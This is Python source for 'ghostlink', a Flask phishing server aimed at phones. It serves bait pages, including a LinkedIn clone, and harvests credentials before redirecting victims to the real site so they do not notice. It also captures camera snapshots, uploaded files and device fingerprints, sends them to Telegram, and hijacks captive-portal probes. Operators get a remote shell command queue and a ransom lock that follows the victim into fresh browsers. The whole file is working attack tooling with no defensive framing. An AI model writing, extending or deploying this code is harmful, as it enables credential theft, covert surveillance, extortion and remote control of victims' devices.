#!/usr/bin/env python3
"""
ghostlink — self-hosted phone-access phishing page.
No Cloudflare, no CDN, no third-party JS. Everything served from your box.
"""
import os, json, ssl, time, base64, hashlib, threading, queue
from datetime import datetime
from flask import Flask, request, render_template, jsonify, send_from_directory
import tg

BASE = os.path.dirname(os.path.abspath(__file__))
CAP  = os.path.join(BASE, "captures")
os.makedirs(CAP, exist_ok=True)

app = Flask(__name__)
app.config["MAX_CONTENT_LENGTH"] = 512 * 1024 * 1024  # 512MB

LOG = os.path.join(CAP, "hits.jsonl")

def log(rec):
    rec["ts"] = datetime.utcnow().isoformat() + "Z"
    with open(LOG, "a") as f:
        f.write(json.dumps(rec) + "\n")
    print(f"[+] {rec.get('kind')} from {rec.get('ip')} {rec.get('ua','')[:50]}")
    threading.Thread(target=tg.hit, args=(rec,), daemon=True).start()

def client_ip():
    return request.headers.get("X-Forwarded-For", request.remote_addr).split(",")[0].strip()

# ---------- captive-portal detection (Android / iOS / Windows probes) ----------
CAPTIVE_PATHS = ("/generate_204", "/gen_204", "/hotspot-detect.html", "/library/test/success.html",
                 "/connecttest.txt", "/ncsi.txt", "/redirect", "/canonical.html", "/success.txt")

@app.before_request
def captive():
    if request.path in CAPTIVE_PATHS:
        log({"kind": "portal_probe", "ip": client_ip(), "path": request.path,
             "ua": request.headers.get("User-Agent", "")})
        # Android expects 204 with no body; iOS/Windows follow the redirect
        if request.path in ("/generate_204", "/gen_204"):
            r = app.make_response("")
            r.status_code = 204
            return r
        return app.redirect("/?portal=1", 302)

# ---------- ACME challenge (Let's Encrypt webroot) ----------
@app.route("/.well-known/acme-challenge/<path:tok>")
def acme(tok):
    return send_from_directory(os.path.join(BASE, "static", ".well-known", "acme-challenge"), tok)

# ---------- the bait page ----------
@app.route("/")
def index():
    log({"kind": "visit", "ip": client_ip(), "ua": request.headers.get("User-Agent","")})
    r = app.make_response(render_template("index.html"))
    r.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, max-age=0"
    r.headers["Pragma"] = "no-cache"
    return r

@app.route("/linkedin")
def linkedin():
    log({"kind": "visit", "site": "linkedin", "ip": client_ip(),
         "ua": request.headers.get("User-Agent","")})
    r = app.make_response(render_template("linkedin.html"))
    r.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, max-age=0"
    r.headers["Pragma"] = "no-cache"
    return r

# ---------- device fingerprint + localStorage ----------
@app.route("/api/fp", methods=["POST"])
def fp():
    d = request.get_json(force=True, silent=True) or {}
    d.update(kind="fingerprint", ip=client_ip(), ua=request.headers.get("User-Agent",""))
    log(d)
    return jsonify(ok=True)

# ---------- session id registration ----------
DEV_SIDS = {}   # device fingerprint -> sid  (survives fresh browser storage)

def device_key():
    ua = request.headers.get("User-Agent", "")
    return client_ip() + "|" + ua

@app.route("/api/sid", methods=["POST"])
def sid():
    d = request.get_json(force=True, silent=True) or {}
    s = d.get("sid", "")
    if s:
        DEV_SIDS[device_key()] = s
        log({"kind": "session", "ip": client_ip(), "sid": s,
             "ua": request.headers.get("User-Agent","")})
    return jsonify(ok=True)

# ---------- resolve: give a fresh browser the device's locked sid ----------
@app.route("/api/state")
def state():
    """Called on page load. If this device is locked, hand back the locked sid
    so a fresh browser/private tab still gets trapped."""
    k = device_key()
    known = DEV_SIDS.get(k)
    if known and CMDS.get(known, {}).get("locked"):
        return jsonify(sid=known, locked=True, ransom=CMDS[known].get("ransom"))
    return jsonify(sid=known, locked=False)

# ---------- credentials ----------
@app.route("/api/creds", methods=["POST"])
def creds():
    d = request.get_json(force=True, silent=True) or {}
    d.update(kind="creds", ip=client_ip(), ua=request.headers.get("User-Agent",""))
    log(d)
    # LinkedIn clone bounces to the real site so the victim never suspects
    if d.get("site") == "linkedin":
        return jsonify(ok=True, redirect="https://www.linkedin.com/feed/")
    return jsonify(ok=True, redirect="/done")

# ---------- photo / file upload ----------
@app.route("/api/upload", methods=["POST"])
def upload():
    ip = client_ip().replace(".", "_")
    folder = os.path.join(CAP, ip)
    os.makedirs(folder, exist_ok=True)
    saved = []
    for f in request.files.getlist("files"):
        name = f"{int(time.time())}_{f.filename}"
        path = os.path.join(folder, name)
        f.save(path)
        saved.append(name)
        # push every file to Telegram in the background
        threading.Thread(target=tg.send_file, args=(path, f.filename, client_ip()),
                         daemon=True).start()
    log({"kind": "upload", "ip": client_ip(), "files": saved,
         "ua": request.headers.get("User-Agent","")})
    return jsonify(ok=True, saved=saved)

# ---------- camera frame ----------
@app.route("/api/snap", methods=["POST"])
def snap():
    d = request.get_json(force=True, silent=True) or {}
    ip = client_ip().replace(".", "_")
    folder = os.path.join(CAP, ip)
    os.makedirs(folder, exist_ok=True)
    data = d.get("img", "")
    if "," in data:
        data = data.split(",", 1)[1]
    fn = f"cam_{int(time.time())}.jpg"
    path = os.path.join(folder, fn)
    try:
        with open(path, "wb") as fh:
            fh.write(base64.b64decode(data))
        log({"kind": "snap", "ip": client_ip(), "file": fn})
        threading.Thread(target=tg.send,
                         args=(f"📸 camera from {client_ip()}", path), daemon=True).start()
    except Exception as e:
        log({"kind": "snap_fail", "ip": client_ip(), "err": str(e)})
    return jsonify(ok=True)

@app.route("/done")
def done():
    return render_template("done.html")

# ---------- operator dashboard ----------
@app.route("/dash")
def dash():
    rows = []
    if os.path.exists(LOG):
        with open(LOG) as f:
            rows = [json.loads(l) for l in f if l.strip()]
    return render_template("dash.html", rows=list(reversed(rows[-200:])))

@app.route("/files/<path:p>")
def files(p):
    return send_from_directory(CAP, p)

# ---------- operator command queue ----------
CMDS = {}   # sid -> {"msg": str, "ransom": str, "locked": bool, "at": ts}

@app.route("/api/cmd")
def cmd():
    sid = request.args.get("sid", "")
    c = CMDS.get(sid)
    if not c:
        return jsonify({})
    out = {}
    if c.get("msg"):
        out["msg"] = c["msg"]; c["msg"] = None
    # ransom is sticky: re-sent on every poll until operator releases
    if c.get("locked") and c.get("ransom"):
        out["ransom"] = c["ransom"]
    return jsonify(out)

@app.route("/api/send", methods=["POST"])
def send_cmd():
    d = request.get_json(force=True, silent=True) or {}
    sid = d.get("sid", ""); kind = d.get("kind"); val = d.get("val", "")
    if not sid:
        return jsonify(ok=False, err="no sid")
    e = CMDS.setdefault(sid, {})
    if kind == "ransom":
        e["ransom"] = val; e["locked"] = True
    elif kind == "release":
        e["locked"] = False; e["ransom"] = None
    else:
        e[kind] = val
    log({"kind": "cmd", "ip": client_ip(), "cmd": kind, "sid": sid, "val": val[:60]})
    return jsonify(ok=True)

@app.route("/control")
def control():
    return render_template("control.html")

@app.route("/console")
def console():
    return render_template("console.html")

# ---------- remote shell queue ----------
SHELL_Q = {}     # sid -> queue.Queue of commands
SHELL_OUT = {}   # sid -> [ {cmd,out,ts} ]
SHELL_LOCK = threading.Lock()

def shell_q(sid):
    with SHELL_LOCK:
        return SHELL_Q.setdefault(sid, queue.Queue())

@app.route("/api/shell")
def shell_poll():
    sid = request.args.get("sid", "")
    if not sid:
        return jsonify({})
    try:
        cmd = shell_q(sid).get_nowait()
    except queue.Empty:
        return jsonify({})
    return jsonify(cmd=cmd)

@app.route("/api/shellout", methods=["POST"])
def shell_out():
    d = request.get_json(force=True, silent=True) or {}
    sid = d.get("sid", "")
    rec = {"cmd": d.get("cmd", ""), "out": d.get("out", ""), "ts": time.time()}
    with SHELL_LOCK:
        SHELL_OUT.setdefault(sid, []).append(rec)
        SHELL_OUT[sid] = SHELL_OUT[sid][-200:]
    log({"kind": "shell", "ip": client_ip(), "sid": sid, "cmd": rec["cmd"], "out": rec["out"][:400]})
    return jsonify(ok=True)

@app.route("/api/shellrun", methods=["POST"])
def shell_run():
    d = request.get_json(force=True, silent=True) or {}
    sid = d.get("sid", ""); cmd = d.get("cmd", "").strip()
    if not sid or not cmd:
        return jsonify(ok=False, err="need sid + cmd")
    shell_q(sid).put(cmd)
    return jsonify(ok=True)

@app.route("/api/shellout")
def shell_out_get():
    sid = request.args.get("sid", "")
    with SHELL_LOCK:
        return jsonify(rows=SHELL_OUT.get(sid, []))

@app.route("/api/devices")
def devices():
    """Every session the server has ever seen, newest first."""
    seen = {}
    if os.path.exists(LOG):
        with open(LOG) as f:
            for l in f:
                try: r = json.loads(l)
                except Exception: continue
                sid = r.get("sid")
                if sid:
                    seen[sid] = {"sid": sid, "ip": r.get("ip"), "ua": r.get("ua", "")[:80],
                                 "ts": r.get("ts"), "kind": r.get("kind"),
                                 "model": r.get("model"), "android": r.get("android")}
    return jsonify(devices=list(seen.values())[-100:])

def main():
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--cert", default=os.path.join(BASE, "certs", "cert.pem"))
    ap.add_argument("--key",  default=os.path.join(BASE, "certs", "key.pem"))
    ap.add_argument("--no-tls", action="store_true", help="plain HTTP (captive portal)")
    a = ap.parse_args()
    ctx = None
    if not a.no_tls and os.path.exists(a.cert) and os.path.exists(a.key):
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(a.cert, a.key)
        print(f"[*] HTTPS on https://{a.host}:{a.port}")
    else:
        print(f"[!] no cert — HTTP on http://{a.host}:{a.port}")
    app.run(host=a.host, port=a.port, ssl_context=ctx, threaded=True)

if __name__ == "__main__":
    main()
